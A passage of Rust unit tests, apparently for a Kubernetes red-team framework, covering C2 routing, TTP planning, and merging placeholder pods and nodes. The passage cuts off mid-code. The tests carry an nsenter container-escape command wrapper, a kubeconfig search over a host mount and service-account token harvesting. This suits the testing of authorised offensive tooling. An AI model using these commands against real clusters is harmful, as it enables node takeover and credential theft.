    let error = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "source-side-redis-read".to_string(),
                target_id: redis_id.clone(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &source_side_redis_armory(),
        )
        .expect_err("source-side command must not fall back to its target");

    assert!(matches!(
        error,
        ExecuteActionError::NoExecChannel(message)
            if message.contains("other than target")
    ));
}

#[test]
fn source_side_procedure_rejects_a_source_route_through_target() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut redis = Pod::new("redis", "oopservability");
    redis.system.ips.push("10.0.0.11".parse().unwrap());
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);
    push_exec_edge(&mut campaign, "sa/default/ran", &redis_id);

    let downstream = Pod::new("downstream", "oopservability");
    let downstream_id = downstream.entity_id().0.clone();
    campaign.entities.insert_typed(downstream);
    push_relation(
        &mut campaign,
        &RceCanExec::new(&redis_id, &downstream_id)
            .with_envelope("downstream-rce ${CMD}".to_string()),
    );

    let error = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "source-side-redis-read".to_string(),
                target_id: redis_id,
                exec_system_id: Some(downstream_id),
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &source_side_redis_armory(),
        )
        .expect_err("source route must never pass through the semantic target");

    assert!(matches!(
        error,
        ExecuteActionError::NoExecChannel(message)
            if message.contains("cannot traverse selected target")
    ));
}

#[test]
fn prepare_action_local_command_never_selects_a_remote_source_for_pod_target() {
    // A semantic Pod target cannot change operator-local placement.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // C2 can exec into entry-hall directly.
    let entry = Pod::new("entry-hall", "default");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_id);

    // redis is a pod target (no direct C2 channel).
    let redis = Pod::new("redis.10-244-1-7", "oopservability");
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);

    // Local command procedure with a remote semantic resource.
    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            is_local_command: Some(true),
            ..Procedure::new("shell", "echo hi")
        }],
        ..Ttp::new("test-local-fallback", "Test Local Fallback", "Discovery")
    }]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "test-local-fallback".to_string(),
                exec_system_id: None,
                auth_identity_id: None,
                target_id: redis_id,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should plan operator-local execution");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert!(exec.exec_chain.is_empty());
    assert_eq!(
        exec.execution_environment.unwrap().system_id.as_deref(),
        Some("system/operator-host")
    );
}

// ---------------------------------------------------------------------------
// IP-placeholder → real pod identity merge tests
// ---------------------------------------------------------------------------

/// Build a minimal JWT with the given payload (no real signature).
fn make_test_jwt(payload_json: &str) -> String {
    use base64::engine::general_purpose::URL_SAFE_NO_PAD;
    use base64::Engine;
    let header = URL_SAFE_NO_PAD.encode(r#"{"alg":"RS256","typ":"JWT"}"#);
    let payload = URL_SAFE_NO_PAD.encode(payload_json);
    format!("{}.{}.fakesig", header, payload)
}

/// When a TTP runs against an IP-placeholder pod and the output contains a
/// service-account token that reveals the real pod name, all relations pointing
/// at the placeholder should be transplanted to the real pod entity.
#[test]
fn ip_placeholder_pod_merged_when_sa_token_reveals_real_name() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));

    // Set up the IP-derived placeholder pod (as if created by rDNS scan).
    let mut placeholder = Pod::new("backend-service.10-244-1-4", "prod");
    placeholder.system.ips.push("10.244.1.4".parse().unwrap());
    let placeholder_id = placeholder.entity_id();
    campaign.entities.insert_typed(placeholder);

    // Wire a k8s.can-exec relation C2 → placeholder.
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &placeholder_id.0);

    // Build a JWT whose claims name the real pod.
    let jwt = make_test_jwt(
        r#"{
        "kubernetes.io": {
            "namespace": "prod",
            "pod": {"name": "backend-xyzabc-123", "uid": "pod-uid-1"},
            "serviceaccount": {"name": "api-sa", "uid": "sa-uid-1"}
        },
        "sub": "system:serviceaccount:prod:api-sa"
    }"#,
    );

    let cmd = sample_exec_ttp(&placeholder_id.0, vec!["rawServiceAccountToken"]);
    let event = sample_event(&jwt);

    campaign.on_ttp_executed(&cmd, &event).unwrap();

    // Placeholder is gone.
    assert!(
        !campaign.entities.contains::<Pod>(&placeholder_id),
        "IP-placeholder pod should have been removed"
    );

    // Real pod exists with merged IP.
    let real_id = EntityId::new("ns/prod/pod/backend-xyzabc-123");
    let real_pod = campaign
        .entities
        .find::<Pod>(&real_id)
        .expect("real pod should exist after merge");
    assert!(
        real_pod
            .system
            .ips
            .iter()
            .any(|ip| ip.to_string() == "10.244.1.4"),
        "IP from placeholder should have been copied to real pod"
    );

    // The exec relation was transplanted to the real pod.
    let rels = campaign.graph.to_relation_summaries();
    let has_exec_to_real = rels
        .iter()
        .any(|r| r.name == "k8s.can-exec" && r.target_id == real_id.0);
    assert!(
        has_exec_to_real,
        "k8s.can-exec should now target the real pod"
    );

    let has_exec_to_placeholder = rels
        .iter()
        .any(|r| r.name == "k8s.can-exec" && r.target_id == placeholder_id.0);
    assert!(
        !has_exec_to_placeholder,
        "k8s.can-exec should no longer target the placeholder"
    );
}

/// When the real pod is already known in the campaign (discovered earlier via
/// the K8s API), running a TTP on the IP-placeholder should still merge the
/// placeholder into the known entity.
#[test]
fn ip_placeholder_merged_when_real_pod_already_in_campaign() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));

    // Pre-existing real pod (from K8s API discovery).
    let real_pod = Pod::new("backend-xyzabc-123", "prod");
    let real_id = real_pod.entity_id();
    campaign.entities.insert_typed(real_pod);

    // IP-derived placeholder (from rDNS scan, created later).
    let mut placeholder = Pod::new("backend-service.10-244-1-4", "prod");
    placeholder.system.ips.push("10.244.1.4".parse().unwrap());
    let placeholder_id = placeholder.entity_id();
    campaign.entities.insert_typed(placeholder);

    // Exec relation points at placeholder (from network-scan phase).
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &placeholder_id.0);

    let jwt = make_test_jwt(
        r#"{
        "kubernetes.io": {
            "namespace": "prod",
            "pod": {"name": "backend-xyzabc-123", "uid": "pod-uid-1"},
            "serviceaccount": {"name": "api-sa", "uid": "sa-uid-1"}
        },
        "sub": "system:serviceaccount:prod:api-sa"
    }"#,
    );

    let cmd = sample_exec_ttp(&placeholder_id.0, vec!["rawServiceAccountToken"]);
    let event = sample_event(&jwt);

    campaign.on_ttp_executed(&cmd, &event).unwrap();

    // Placeholder removed.
    assert!(
        !campaign.entities.contains::<Pod>(&placeholder_id),
        "IP-placeholder pod should have been removed"
    );

    // Real pod still exists and now carries the IP.
    let real_pod = campaign
        .entities
        .find::<Pod>(&real_id)
        .expect("real pod should survive");
    assert!(
        real_pod
            .system
            .ips
            .iter()
            .any(|ip| ip.to_string() == "10.244.1.4"),
        "IP should be merged into the pre-existing real pod"
    );

    // Exec relation transplanted.
    assert!(
        campaign
            .graph
            .to_relation_summaries()
            .iter()
            .any(|r| r.name == "k8s.can-exec" && r.target_id == real_id.0),
        "k8s.can-exec should target the real pod"
    );
}

// ---------------------------------------------------------------------------
// sys.node-name - placeholder node identity resolution tests
// ---------------------------------------------------------------------------

#[test]
fn sys_node_name_merges_placeholder_node_into_real_node_when_target_is_node() {
    // Setup: a pod escaped to a placeholder node.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    // Placeholder uses escape_<pod-name> format.
    let placeholder = K8sNode::new("escape_attacker");
    let placeholder_id = placeholder.entity_id().0.clone();
    campaign.entities.insert_typed(placeholder);
    push_relation(&mut campaign, &RunsOn::new(&pod_id, &placeholder_id));
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &placeholder_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}".to_string()),
    );

    // Simulate on_ttp_executed: the escape already ran; now a follow-up
    // `hostname` command targeted at the placeholder node returns the real name.
    let cmd = sample_exec_ttp(&placeholder_id, vec!["sys.node-name"]);
    let event = sample_event("worker-node-1");

    campaign
        .on_ttp_executed(&cmd, &event)
        .expect("should succeed");

    // The real node entity should exist.
    let real_id = EntityId::new("node/worker-node-1");
    assert!(
        campaign.entities.contains::<K8sNode>(&real_id),
        "real node entity should exist after sys.node-name resolution"
    );

    // The placeholder should be gone.
    let stale_id = EntityId::new(&placeholder_id);
    assert!(
        !campaign.entities.contains::<K8sNode>(&stale_id),
        "placeholder node should have been removed"
    );

    // ContainerEscape edge should point at the real node, not the placeholder.
    let real_node_eid = EntityId::new("node/worker-node-1");
    let pod_eid = EntityId::new(&pod_id);
    let escape_edges = campaign.graph.targets_of(&pod_eid, "container.escape");
    assert!(
        escape_edges.contains(&&real_node_eid),
        "ContainerEscape edge should target the real node after merge"
    );
}

#[test]
fn sys_node_name_merges_placeholder_when_target_is_pod_after_escape() {
    // The escape TTP may be attributed to the pod (semantic target = pod),
    // and the follow-up hostname command is also targeted at the pod.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    let placeholder = K8sNode::new("escape_attacker");
    let placeholder_id = placeholder.entity_id().0.clone();
    campaign.entities.insert_typed(placeholder);
    push_relation(&mut campaign, &RunsOn::new(&pod_id, &placeholder_id));
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &placeholder_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}".to_string()),
    );

    // sys.node-name targeted at the pod (not the node).
    let cmd = sample_exec_ttp(&pod_id, vec!["sys.node-name"]);
    let event = sample_event("worker-node-2");

    campaign
        .on_ttp_executed(&cmd, &event)
        .expect("should succeed");

    let real_id = EntityId::new("node/worker-node-2");
    assert!(
        campaign.entities.contains::<K8sNode>(&real_id),
        "real node should exist"
    );
    assert!(
        !campaign
            .entities
            .contains::<K8sNode>(&EntityId::new(&placeholder_id)),
        "placeholder should be gone"
    );
}

#[test]
fn sys_node_name_preserves_access_level_from_placeholder_node() {
    // The placeholder node gets AccessLevel::Exec when the ContainerEscape edge
    // is inserted. After sys.node-name resolves the real name, the access level
    // must be preserved on the real node via merge_node_entities.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let pod = Pod::new("victim", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    let placeholder = K8sNode::new("escape_victim");
    let placeholder_id = placeholder.entity_id().0.clone();
    campaign.entities.insert_typed(placeholder);
    push_relation(&mut campaign, &RunsOn::new(&pod_id, &placeholder_id));
    // ContainerEscape edge upgrades the placeholder node's AccessLevel to Exec.
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &placeholder_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}".to_string()),
    );

    // Sanity check: placeholder has Exec access.
    let ph_eid = EntityId::new(&placeholder_id);
    let ph_access = campaign
        .entities
        .find::<K8sNode>(&ph_eid)
        .map(|n| n.system.access_level);
    assert_eq!(
        ph_access,
        Some(AccessLevel::Exec),
        "placeholder must have Exec access"
    );

    // sys.node-name targeted at the placeholder node resolves the real name.
    let cmd = sample_exec_ttp(&placeholder_id, vec!["sys.node-name"]);
    let event = sample_event("worker-4");
    campaign
        .on_ttp_executed(&cmd, &event)
        .expect("should succeed");

    // Real node should inherit the Exec access level from the placeholder.
    let real_eid = EntityId::new("node/worker-4");
    let real_access = campaign
        .entities
        .find::<K8sNode>(&real_eid)
        .map(|n| n.system.access_level);
    assert_eq!(
        real_access,
        Some(AccessLevel::Exec),
        "real node must inherit Exec access level from placeholder"
    );
}

// ---------------------------------------------------------------------------
// ContainerEscape relation tests
// ---------------------------------------------------------------------------

#[test]
fn container_escape_relation_routes_to_node() {
    // When a ContainerEscape relation exists pod → node,
    // resolve_exec_channel for the node should hop through the pod.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // Compromised pod (C2 has direct exec into it).
    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    // Node the pod runs on.
    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    // Escape relation: pod → node with nsenter envelope.
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &node_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}"),
    );
    push_relation(&mut campaign, &RunsOn::new(&pod_id, &node_id));

    let ch = campaign
        .resolve_exec_channel(&node_id)
        .expect("should route to node via container escape edge");

    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(ch.hops, vec![pod_id], "should hop through attacker pod");
}

#[test]
fn container_escape_routes_node_through_pod_session_when_active() {
    // When the pod has an active kubectl-exec session, routing to the node via
    // ContainerEscape should use that session as the backend so nsenter-wrapped
    // commands travel through the interactive shell instead of a fresh exec.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut pod = Pod::new("attacker", "default");
    let session_id = "ns-default-pod-attacker";
    pod.system.sessions.push(SessionInfo {
        id: session_id.to_string(),
        kind: "kubectl-exec".to_string(),
        port: None,
        status: SessionStatus::Active,
    });
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "c2/ran", &pod_id);

    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &node_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}"),
    );
    push_relation(&mut campaign, &RunsOn::new(&pod_id, &node_id));

    let ch = campaign
        .resolve_exec_channel(&node_id)
        .expect("should route to node via container escape edge");

    assert_eq!(
        ch.backend_id, "session/ns-default-pod-attacker",
        "campaign routing must preserve the live source session selected by planning"
    );
    assert_eq!(
        ch.hops,
        vec![pod_id],
        "should still hop through attacker pod"
    );
}

#[test]
fn hostname_on_placeholder_node_updates_entity_id_after_escape() {
    // After a container escape the placeholder node is named after the pod's
    // short name.  Running hostname (sys.node-name) on the placeholder should
    // alias it to the real node and migrate all edges.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut pod = Pod::new("attacker", "default");
    pod.system.sessions.push(SessionInfo {
        id: "ns-default-pod-attacker".to_string(),
        kind: "kubectl-exec".to_string(),
        port: None,
        status: SessionStatus::Active,
    });
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "c2/ran", &pod_id);

    // Placeholder node produced by container.escape when no node name was known.
    let placeholder = K8sNode::new("escape_attacker");
    let placeholder_id = placeholder.entity_id().0.clone();
    campaign.entities.insert_typed(placeholder);
    push_relation(&mut campaign, &RunsOn::new(&pod_id, &placeholder_id));
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &placeholder_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}"),
    );

    // hostname is targeted at the placeholder node; returns the real node name.
    let cmd = sample_exec_ttp(&placeholder_id, vec!["sys.node-name"]);
    let event = sample_event("gke-cluster-worker-1");
    campaign
        .on_ttp_executed(&cmd, &event)
        .expect("should succeed");

    let real_id = EntityId::new("node/gke-cluster-worker-1");
    assert!(
        campaign.entities.contains::<K8sNode>(&real_id),
        "real node should exist after hostname update"
    );
    assert!(
        !campaign
            .entities
            .contains::<K8sNode>(&EntityId::new(&placeholder_id)),
        "placeholder node/escape_attacker should be removed"
    );

    // ContainerEscape and RunsOn edges should point at the real node.
    let pod_eid = EntityId::new(&pod_id);
    let escape_targets = campaign.graph.targets_of(&pod_eid, "container.escape");
    assert!(
        escape_targets.contains(&&real_id),
        "ContainerEscape edge should target the real node after hostname update"
    );

    // Routing to the real node should still go through the pod's session.
    let ch = campaign
        .resolve_exec_channel(&real_id.0)
        .expect("should route via ContainerEscape");
    assert_eq!(ch.hops, vec![pod_id], "should hop through the pod");
}

#[test]
fn container_escape_upgrades_node_access_level() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    // Before escape: node has no exec access.
    assert_eq!(
        campaign
            .entities
            .find::<K8sNode>(&EntityId::new(&node_id))
            .unwrap()
            .system
            .access_level,
        AccessLevel::None
    );

    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &node_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}"),
    );

    // After escape: node access_level should be Exec.
    assert_eq!(
        campaign
            .entities
            .find::<K8sNode>(&EntityId::new(&node_id))
            .unwrap()
            .system
            .access_level,
        AccessLevel::Exec,
        "node should have Exec access after ContainerEscape relation is inserted"
    );
}

#[test]
fn container_escape_envelope_wraps_command_correctly() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &node_id)
            .with_envelope("nsenter -t 1 -m -u -i -n -p -- ${CMD}"),
    );

    // The graph edge should carry the envelope.
    let summaries = campaign.graph.to_relation_summaries();
    let escape_edge = summaries
        .iter()
        .find(|r| r.name == "container.escape")
        .expect("container.escape edge should be in graph");

    assert_eq!(
        escape_edge.envelope.as_deref(),
        Some("nsenter -t 1 -m -u -i -n -p -- ${CMD}")
    );

    // wrap_command should substitute ${CMD}.
    let wrapped = escape_edge.wrap_command("id");
    assert_eq!(wrapped, "nsenter -t 1 -m -u -i -n -p -- id");
}

#[test]
fn parallel_transit_edge_cannot_replace_selected_container_escape_transport() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &pod_id);
    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0;
    campaign.entities.insert_typed(node);
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &node_id).with_envelope("nsenter -- ${CMD}"),
    );
    // Insert the transit-only parallel edge after the realizable terminal edge.
    // Routing must retain the exact edge selected by Dijkstra.
    push_relation(&mut campaign, &KubeletExecSource::new(&pod_id, &node_id));

    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            run_on_target: Some(true),
            ..Procedure::new("shell", "id")
        }],
        ..Ttp::new("test-ttp", "Run on node", "Execution")
    }]);
    let exec = campaign
        .prepare_action(action_request(&node_id, None), &armory)
        .expect("container escape remains a realizable terminal route");

    assert_eq!(exec.exec_chain, vec![pod_id, node_id.clone()]);
    assert_eq!(exec.procedure.command, "nsenter -- id");
    assert_eq!(
        exec.execution_environment
            .as_ref()
            .and_then(|environment| environment.system_id.as_deref()),
        Some(node_id.as_str())
    );
}

#[test]
fn transport_provenance_skips_shell_assignment_prefixes() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &pod_id);
    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0;
    campaign.entities.insert_typed(node);
    push_relation(
        &mut campaign,
        &ContainerEscape::new(&pod_id, &node_id).with_envelope("TASK_VALUE=1 /opt/runner ${CMD}"),
    );
    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            run_on_target: Some(true),
            ..Procedure::new("shell", "id")
        }],
        ..Ttp::new("test-ttp", "Run on node", "Execution")
    }]);

    let exec = campaign
        .prepare_action(action_request(&node_id, None), &armory)
        .expect("assignment-prefixed transport remains executable");

    assert_eq!(exec.procedure.command, "TASK_VALUE=1 /opt/runner id");
    assert_eq!(
        exec.transport_environment
            .as_ref()
            .and_then(|environment| environment.tool.as_deref()),
        Some("runner")
    );
}

#[test]
fn container_escape_effect_creates_node_when_runs_on_exists_in_graph() {
    // When the pod already has a runs-on edge, the effect should reuse that
    // node (via TARGET_NODE_ID injected from the graph in on_ttp_executed).
    // This test validates the effect handler directly with a pre-populated ctx.
    use crate::effects::parse_effect;
    let mut ctx = std::collections::HashMap::new();
    ctx.insert("TARGET_NODE_ID".into(), "node/worker-1".into());
    ctx.insert(
        "PROCEDURE_CMD".into(),
        "nsenter -t 1 -m -u -i -n -p -- ${CMD}".into(),
    );

    let pod_id = "ns/default/pod/attacker";
    let update = parse_effect(&format!("container.escape({})", pod_id), &ctx).unwrap();

    // Node entity emitted.
    assert_eq!(update.new_entities.len(), 1);
    let node = update.new_entities[0]
        .as_any()
        .downcast_ref::<K8sNode>()
        .unwrap();
    assert_eq!(node.entity_name(), "worker-1");

    // Both RunsOn and ContainerEscape emitted.
    assert_eq!(update.new_relations.len(), 2);
    let ro = update
        .new_relations
        .iter()
        .find(|r| r.relation_name() == "runs-on")
        .unwrap();
    assert_eq!(ro.target_id().0, "node/worker-1");
    let esc = update
        .new_relations
        .iter()
        .find(|r| r.relation_name() == "container.escape")
        .unwrap();
    assert_eq!(esc.target_id().0, "node/worker-1");
}

#[test]
fn container_escape_effect_creates_placeholder_node_when_no_node_known() {
    use crate::effects::parse_effect;
    let ctx = std::collections::HashMap::new();

    let pod_id = "ns/default/pod/attacker";
    let update = parse_effect(&format!("container.escape({})", pod_id), &ctx).unwrap();

    // Node entity still emitted (placeholder).
    assert_eq!(update.new_entities.len(), 1);
    // Both relations still emitted.
    assert_eq!(update.new_relations.len(), 2);
    // Source is correct on the escape edge.
    let esc = update
        .new_relations
        .iter()
        .find(|r| r.relation_name() == "container.escape")
        .unwrap();
    assert_eq!(esc.source_id().0, pod_id);
    // RunsOn and ContainerEscape target the same (placeholder) node.
    let ro = update
        .new_relations
        .iter()
        .find(|r| r.relation_name() == "runs-on")
        .unwrap();
    assert_eq!(ro.target_id(), esc.target_id());
}

#[test]
fn container_escape_node_is_authoritative_when_pod_has_node_name() {
    // When the pod entity has node_name set (from the K8s API), the node
    // created by container.escape should carry NameConfidence::Authoritative.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut pod = Pod::new("attacker", "default");
    pod.node_name = Some("worker-1".to_string());
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    let cmd = sample_exec_ttp(&pod_id, vec!["container.escape(sys)"]);
    let event = sample_event("ok");
    campaign
        .on_ttp_executed(&cmd, &event)
        .expect("should succeed");

    let node_eid = EntityId::new("node/worker-1");
    let node = campaign
        .entities
        .find::<K8sNode>(&node_eid)
        .expect("node/worker-1 should exist");
    assert_eq!(
        node.name_confidence,
        ran_domain::NameConfidence::Authoritative,
        "node from pod.node_name should be authoritative"
    );
}

#[test]
fn container_escape_placeholder_node_is_derived_when_pod_has_no_node_name() {
    // When the pod has no node_name, the placeholder node should be Derived.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    let cmd = sample_exec_ttp(&pod_id, vec!["container.escape(sys)"]);
    let event = sample_event("ok");
    campaign
        .on_ttp_executed(&cmd, &event)
        .expect("should succeed");

    let placeholder_eid = EntityId::new("node/escape_attacker");
    let node = campaign
        .entities
        .find::<K8sNode>(&placeholder_eid)
        .expect("node/escape_attacker should exist");
    assert_eq!(
        node.name_confidence,
        ran_domain::NameConfidence::Derived,
        "placeholder node should be derived"
    );
}

#[test]
fn src_mount_path_grounded_for_non_lateral_ttp() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // The exec system (pivot) - has a can-exec path to the target.
    let exec_pod = Pod::new("pivot", "default");
    let exec_id = exec_pod.entity_id().0.clone();
    campaign.entities.insert_typed(exec_pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &exec_id);

    // The target pod - this is where the command actually runs, so its
    // host_paths are what ${SRC.MOUNT_PATH} should resolve to.
    let mut target = Pod::new("target", "kube-system");
    target.volume_mounts.push(ran_domain::Mount {
        name: "host".to_string(),
        mount_root: "/".to_string(),
        mount_point: "/host".to_string(),
        mount_type: None,
        is_host_path: true,
        read_only: false,
    });
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, &exec_id, &target_id);

    let armory = Armory::from_ttps(vec![Ttp {
        params: vec![TtpParam {
            name: "MOUNT_PATH".to_string(),
            param_type: "string".to_string(),
            description: "host mount path".to_string(),
            required: false,
            default: "${SRC.MOUNT_PATH}/etc/kubernetes".to_string(),
            options: vec![],
        }],
        procedures: vec![Procedure::new("grep", "grep -r ${MOUNT_PATH}")],
        ..Ttp::new("scan-node", "Search kubeconfig files", "Discovery")
    }]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "scan-node".to_string(),
                target_id: target_id.clone(),
                exec_system_id: Some(exec_id.clone()),
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should prepare action");

    assert!(
        exec.procedure.command.contains("/host/etc/kubernetes"),
        "expected ${{SRC.MOUNT_PATH}} resolved to /host, got: {}",
        exec.procedure.command
    );
}

// ---------------------------------------------------------------------------
// prepare_action_with_ttp - direct pipeline invocation
// ---------------------------------------------------------------------------

#[test]
fn prepare_action_with_ttp_produces_same_result_as_prepare_action() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let ttp = Ttp {
        procedures: vec![Procedure::new("shell", "id")],
        ..Ttp::new("test-ttp", "Test TTP", "Discovery")
    };

    let exec = campaign
        .prepare_action_with_ttp(
            target_id.clone(),
            None,
            None,
            None,
            ttp,
            std::collections::HashMap::new(),
            &Armory::from_ttps(vec![]),
        )
        .expect("should prepare action");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert_eq!(exec.target_id, target_id);
}

#[test]
fn prepare_action_rejects_explicit_procedure_with_known_absent_tool() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let mut pod = Pod::new("demo", "default");
    pod.system
        .binaries
        .insert("apt".to_string(), BinaryPresence::Absent);
    pod.system.binaries.insert(
        "apk".to_string(),
        BinaryPresence::Present("/sbin/apk".to_string()),
    );
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let ttp = Ttp {
        procedures: vec![
            Procedure {
                tool: Some("apt".to_string()),
                ..Procedure::new("ubuntu", "apt-get install -y curl")
            },
            Procedure {
                tool: Some("apk".to_string()),
                ..Procedure::new("alpine", "apk add curl")
            },
        ],
        ..Ttp::new("install-package", "Install Package", "Execution")
    };

    assert!(matches!(
        campaign.prepare_action_with_ttp(
            target_id,
            None,
            None,
            Some("ubuntu".to_string()),
            ttp,
            HashMap::new(),
            &Armory::from_ttps(vec![]),
        ),
        Err(ExecuteActionError::InvalidInput(message))
            if message.contains("requires tool 'apt'")
                && message.contains("known to be absent")
    ));
}

#[test]
fn local_kubectl_procedure_uses_default_kubeconfig_without_identity() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let ttp = Ttp {
        procedures: vec![Procedure {
            is_local_command: Some(true),
            ..Procedure::new("kubectl", "kubectl get namespaces")
        }],
        ..Ttp::new("local-kubectl", "Local kubectl", "Execution")
    };

    let exec = campaign
        .prepare_action_with_ttp(
            BUILTIN_C2_ID.to_string(),
            None,
            None,
            None,
            ttp,
            HashMap::new(),
            &Armory::from_ttps(vec![]),
        )
        .expect("local kubectl should use its default configuration");

    assert_eq!(exec.auth_identity_id, None);
    assert_eq!(exec.procedure.command, "kubectl get namespaces");
}

// ---------------------------------------------------------------------------
// build_cleanup_actions tests
// ---------------------------------------------------------------------------

fn cleanup_armory() -> Armory {
    Armory::from_ttps(vec![
        Ttp {
            params: vec![TtpParam {
                name: "PKG".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: false,
                default: "curl".to_string(),
                options: vec![],
            }],
            procedures: vec![Procedure {
